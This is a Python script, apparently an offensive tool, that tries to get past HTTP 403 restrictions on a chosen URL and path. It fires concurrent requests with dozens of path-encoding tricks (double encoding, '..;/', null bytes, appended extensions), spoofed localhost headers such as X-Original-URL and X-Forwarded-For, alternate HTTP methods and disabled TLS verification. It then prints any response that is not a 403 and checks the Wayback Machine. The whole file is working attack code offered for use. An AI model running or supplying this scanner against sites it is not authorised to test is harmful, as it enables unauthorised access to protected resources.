import requests
import urllib.parse
import concurrent.futures
import random

def bypass_403(url, path):
    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    
    paths = [
        path, f"/{path}/", f"/{path}/.", f"./{path}", f"{path}/.", f"//{path}//",
        f"{path}?x=1", f"{path}#", f"{path}%20", f"{path}%09", f"{path}%23", f"{path}%2e",
        f"/%2e%2e/{path}", f"..;/{path}", f";/{path}", f"{path}..;/", f"{path};/",
        f"%2e/{path}", f"{path}%00", f"{path}%0a", f"{path}%0d", f"{path}%09", f"{path}%20",
        f"/{path}/test", f"{path}/test", f"{path}.html", f"{path}.php", f"{path}.json",
        urllib.parse.quote(path), urllib.parse.quote(path, safe=''), 
        urllib.parse.quote(urllib.parse.quote(path))
    ]
    
    headers_list = [
        {"X-Original-URL": path, "X-Forwarded-For": "127.0.0.1"},
        {"X-Rewrite-URL": path, "X-Forwarded-Host": "127.0.0.1"},
        {"X-Custom-IP-Authorization": "127.0.0.1", "X-Host": "localhost"},
        {"X-Forwarded-For": "http://127.0.0.1", "X-Real-IP": "127.0.0.1"},
        {"Client-IP": "127.0.0.1", "X-Originating-IP": "127.0.0.1"},
        {"Referer": f"{url}/admin", "X-Proxy-Host": "127.0.0.1"}
    ]
    
    methods = ["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS", "TRACE", "TRACK"]
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as executor:
        futures = []
        for p in paths[:15]:
            full_url = f"{url}/{p.lstrip('/')}"
            futures.append(executor.submit(requests.get, full_url, headers=headers_list[0], verify=False, timeout=5))
        
        for headers in headers_list:
            futures.append(executor.submit(requests.get, f"{url}/{path.lstrip('/')}", headers=headers, verify=False, timeout=5))
        
        for method in methods[:5]:
            futures.append(executor.submit(requests.request, method, f"{url}/{path.lstrip('/')}", verify=False, timeout=5))
        
        for future in futures:
            try:
                r = future.result()
                if r.status_code != 403:
                    print(f"{r.status_code} | {len(r.content)} | {r.request.method} {r.url}")
            except:
                pass
    
    try:
        r = requests.get(f"https://web.archive.org/cdx/search/cdx?url={url}/{path}&output=json&limit=1", verify=False, timeout=10)
        if r.status_code == 200 and len(r.json()) > 1:
            print(f"WAYBACK | {r.json()[1][2]}")
    except:
        pass

if __name__ == "__main__":
    url = input("URL: ")
    path = input("Path: ")
    bypass_403(url, path)
